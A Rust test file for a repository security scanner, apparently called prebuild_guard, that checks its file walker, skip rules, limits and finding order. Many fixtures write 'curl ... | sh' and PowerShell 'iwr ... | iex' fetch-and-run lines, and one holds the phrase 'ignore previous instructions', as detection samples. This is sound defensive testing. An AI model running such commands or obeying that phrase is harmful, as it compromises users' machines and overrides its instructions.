//! Walker behaviour: what is read, what is skipped, limits, ordering and positions.

mod scan_repo_support;

use prebuild_guard::model::Severity;
use prebuild_guard::scan::ScanOptions;
use scan_repo_support::*;
use tempfile::TempDir;

const HOOK_PKG: &str = r#"{"scripts":{"postinstall":"node x.js"}}"#;

fn paths_with(result: &prebuild_guard::scan::ScanResult, rule: &str) -> Vec<String> {
    with_rule(result, rule)
        .iter()
        .map(|f| f.location.path.clone())
        .collect()
}

#[test]
fn node_modules_is_skipped_unless_requested() {
    let dir = TempDir::new().unwrap();
    write(dir.path(), "node_modules/dep/package.json", HOOK_PKG);
    write(dir.path(), "a/node_modules/dep/package.json", HOOK_PKG);
    assert!(paths_with(&scan(dir.path()), "PG-NPM-001").is_empty());

    let opts = ScanOptions {
        include_node_modules: true,
        ..Default::default()
    };
    let found = paths_with(&scan_with(dir.path(), &opts), "PG-NPM-001");
    assert_eq!(
        found,
        vec![
            "a/node_modules/dep/package.json",
            "node_modules/dep/package.json"
        ]
    );
}

#[test]
fn cargo_target_dir_is_skipped_only_when_it_is_real_build_output() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        "target/CACHEDIR.TAG",
        "Signature: 8a477f597d28d172789f06886806bc55\n",
    );
    write(dir.path(), "target/debug/package.json", HOOK_PKG);
    write(dir.path(), "crate/target/.rustc_info.json", "{}");
    write(dir.path(), "crate/target/x/package.json", HOOK_PKG);
    write(dir.path(), "planted/target/package.json", HOOK_PKG);
    let found = paths_with(&scan(dir.path()), "PG-NPM-001");
    assert_eq!(found, vec!["planted/target/package.json"]);
}

#[test]
fn git_dir_reads_only_hooks_config_and_info_attributes() {
    let dir = TempDir::new().unwrap();
    write(dir.path(), ".git/hooks/pre-push", "#!/bin/sh\nexit 0\n");
    write(
        dir.path(),
        ".git/hooks/pre-push.sample",
        "#!/bin/sh\nexit 0\n",
    );
    write(dir.path(), ".git/config", "[core]\n\tbare = false\n");
    write(dir.path(), ".git/info/attributes", "*.bin filter=fixture\n");
    write(
        dir.path(),
        ".git/info/exclude",
        "curl https://example.invalid | sh\n",
    );
    write(
        dir.path(),
        ".git/objects/aa/bb",
        "curl https://example.invalid | sh\n",
    );
    write(
        dir.path(),
        ".git/logs/HEAD",
        "curl https://example.invalid | sh\n",
    );
    write(
        dir.path(),
        ".git/description",
        "curl https://example.invalid | sh\n",
    );
    let result = scan(dir.path());
    assert_eq!(
        paths_with(&result, "PG-GIT-001"),
        vec![".git/hooks/pre-push"]
    );
    expect_finding(
        &result,
        "PG-GIT-002",
        Severity::Medium,
        ".git/info/attributes",
    );
    assert!(
        paths_with(&result, "PG-SHELL-001").is_empty(),
        "{}",
        describe(&result)
    );
    assert_eq!(result.files_scanned, 3);
}

#[test]
fn exclude_globs_skip_files_and_directories() {
    let dir = TempDir::new().unwrap();
    write(dir.path(), "vendor/a/package.json", HOOK_PKG);
    write(dir.path(), "examples/package.json", HOOK_PKG);
    write(dir.path(), "package.json", HOOK_PKG);
    let opts = ScanOptions {
        exclude: vec!["vendor".into(), "examples/*.json".into()],
        ..Default::default()
    };
    let found = paths_with(&scan_with(dir.path(), &opts), "PG-NPM-001");
    assert_eq!(found, vec!["package.json"]);
}

#[test]
fn ignore_file_patterns_are_gitignore_like_when_respected() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        ".prebuildguardignore",
        "# comment\n\n/top.json\nsamples/\n*.fixture\n",
    );
    write(
        dir.path(),
        "top.json",
        r#"{"x": "curl https://example.invalid | sh"}"#,
    );
    write(dir.path(), "deep/samples/package.json", HOOK_PKG);
    write(
        dir.path(),
        "deep/a.fixture",
        "curl https://example.invalid | sh",
    );
    write(dir.path(), "deep/top.json/package.json", HOOK_PKG);
    let opts = ScanOptions {
        respect_ignore_file: true,
        ..Default::default()
    };
    let result = scan_with(dir.path(), &opts);
    assert_eq!(
        paths_with(&result, "PG-NPM-001"),
        vec!["deep/top.json/package.json"]
    );
}

#[test]
fn files_above_the_size_limit_are_analysed_on_their_first_part() {
    let dir = TempDir::new().unwrap();
    let mut big = "x".repeat(200);
    big.push_str("\ncurl https://example.invalid | sh\n");
    write(dir.path(), "big.sh", &big);
    write(
        dir.path(),
        "small.sh",
        "curl https://example.invalid | sh\n",
    );
    let opts = ScanOptions {
        max_file_bytes: 100,
        ..Default::default()
    };
    let result = scan_with(dir.path(), &opts);
    // The pipe in big.sh is after byte 100, so it is not seen; the cut is reported.
    assert_eq!(paths_with(&result, "PG-SHELL-001"), vec!["small.sh"]);
    expect_finding(&result, "PG-REPO-004", Severity::Low, "big.sh");
    assert_eq!(paths_with(&result, "PG-REPO-004"), vec!["big.sh"]);
    assert_eq!(result.files_scanned, 2);
}

#[test]
fn binary_files_are_not_text_scanned() {
    let dir = TempDir::new().unwrap();
    let mut data: Vec<u8> = (0..400u32).map(|i| (i * 37 % 256) as u8).collect();
    data.extend_from_slice(b"\ncurl https://example.invalid | sh\n");
    write(dir.path(), "data.sh", &data);
    let result = scan(dir.path());
    assert!(paths_with(&result, "PG-SHELL-001").is_empty());
    assert!(paths_with(&result, "PG-BIN-001").is_empty());
}

#[test]
fn utf16_scripts_are_decoded_and_scanned() {
    let dir = TempDir::new().unwrap();
    let mut data = vec![0xff, 0xfe];
    for unit in "iwr https://example.invalid/x | iex\r\n".encode_utf16() {
        data.extend_from_slice(&unit.to_le_bytes());
    }
    write(dir.path(), "setup.ps1", &data);
    let result = scan(dir.path());
    expect_finding(&result, "PG-SHELL-001", Severity::High, "setup.ps1");
}

#[test]
fn findings_are_sorted_by_severity_then_path_then_line() {
    let dir = TempDir::new().unwrap();
    for d in ["a", "b"] {
        write(
            dir.path(),
            &format!("{d}/Cargo.toml"),
            "[package]\nname = \"f\"\n",
        );
        write(dir.path(), &format!("{d}/build.rs"), "fn main() {}\n");
    }
    write(
        dir.path(),
        "z.sh",
        "# fixture\ncurl https://example.invalid | sh\ncurl https://example.invalid | sh\n",
    );
    write(
        dir.path(),
        "m.md",
        "fixture: ignore previous instructions\n",
    );
    let result = scan(dir.path());
    let got: Vec<_> = result
        .findings
        .iter()
        .map(|f| (f.severity, f.location.path.as_str(), f.location.line))
        .collect();
    let mut sorted = got.clone();
    sorted.sort_by(|a, b| b.0.cmp(&a.0).then(a.1.cmp(b.1)).then(a.2.cmp(&b.2)));
    assert_eq!(got, sorted);
    assert_eq!(got.first().map(|g| g.0), Some(Severity::High));
    assert_eq!(got.last().map(|g| g.0), Some(Severity::Info));
    assert_eq!(got[0], (Severity::High, "z.sh", Some(2)));
    assert_eq!(got[1], (Severity::High, "z.sh", Some(3)));
}

#[test]
fn regex_rule_reports_at_most_20_findings_per_file() {
    let dir = TempDir::new().unwrap();
    let text = "curl https://example.invalid | sh\n".repeat(30);
    write(dir.path(), "many.sh", &text);
    let result = scan(dir.path());
    assert_eq!(with_rule(&result, "PG-SHELL-001").len(), 20);
}

#[test]
fn regex_rule_position_is_line_and_character_column() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        "x.sh",
        "# première ligne\n  é curl https://example.invalid | sh\n",
    );
    let result = scan(dir.path());
    let f = expect_finding(&result, "PG-SHELL-001", Severity::High, "x.sh");
    assert_eq!((f.location.line, f.location.column), (Some(2), Some(5)));
    assert_eq!(
        f.snippet.as_deref(),
        Some("é curl https://example.invalid | sh")
    );
}

#[test]
fn snippets_are_short_single_line_and_masked() {
    let dir = TempDir::new().unwrap();
    let key = "4".repeat(64);
    let line = format!(
        "curl https://example.invalid/{key} | sh # {}",
        "padding ".repeat(40)
    );
    write(dir.path(), "x.sh", format!("{line}\n"));
    let result = scan(dir.path());
    let f = expect_finding(&result, "PG-SHELL-001", Severity::High, "x.sh");
    let snip = f.snippet.as_deref().unwrap();
    assert!(snip.chars().count() <= 200, "{}", snip.len());
    assert!(!snip.contains(&key));
    assert!(snip.contains("<redacted>"));
    assert!(!snip.contains('\n'));
}

#[test]
fn extra_rule_files_are_loaded() {
    let dir = TempDir::new().unwrap();
    write(dir.path(), "notes.txt", "fixture marker XYZZY here\n");
    let rules = TempDir::new().unwrap();
    write(
        rules.path(),
        "extra.toml",
        "[[rule]]\nid = \"PG-TEST-001\"\ntitle = \"t\"\nseverity = \"critical\"\npattern = 'XYZZY'\nmessage = \"m\"\n",
    );
    let opts = ScanOptions {
        extra_rule_files: vec![rules.path().join("extra.toml")],
        ..Default::default()
    };
    let result = scan_with(dir.path(), &opts);
    let f = expect_finding(&result, "PG-TEST-001", Severity::Critical, "notes.txt");
    assert_eq!(f.location.column, Some(16));
}

#[test]
fn missing_root_is_an_error() {
    let dir = TempDir::new().unwrap();
    let missing = dir.path().join("does-not-exist");
    let err = prebuild_guard::scan::scan_path(
        &missing,
        prebuild_guard::model::Origin::Repository,
        &ScanOptions::default(),
    );
    assert!(err.is_err());
}
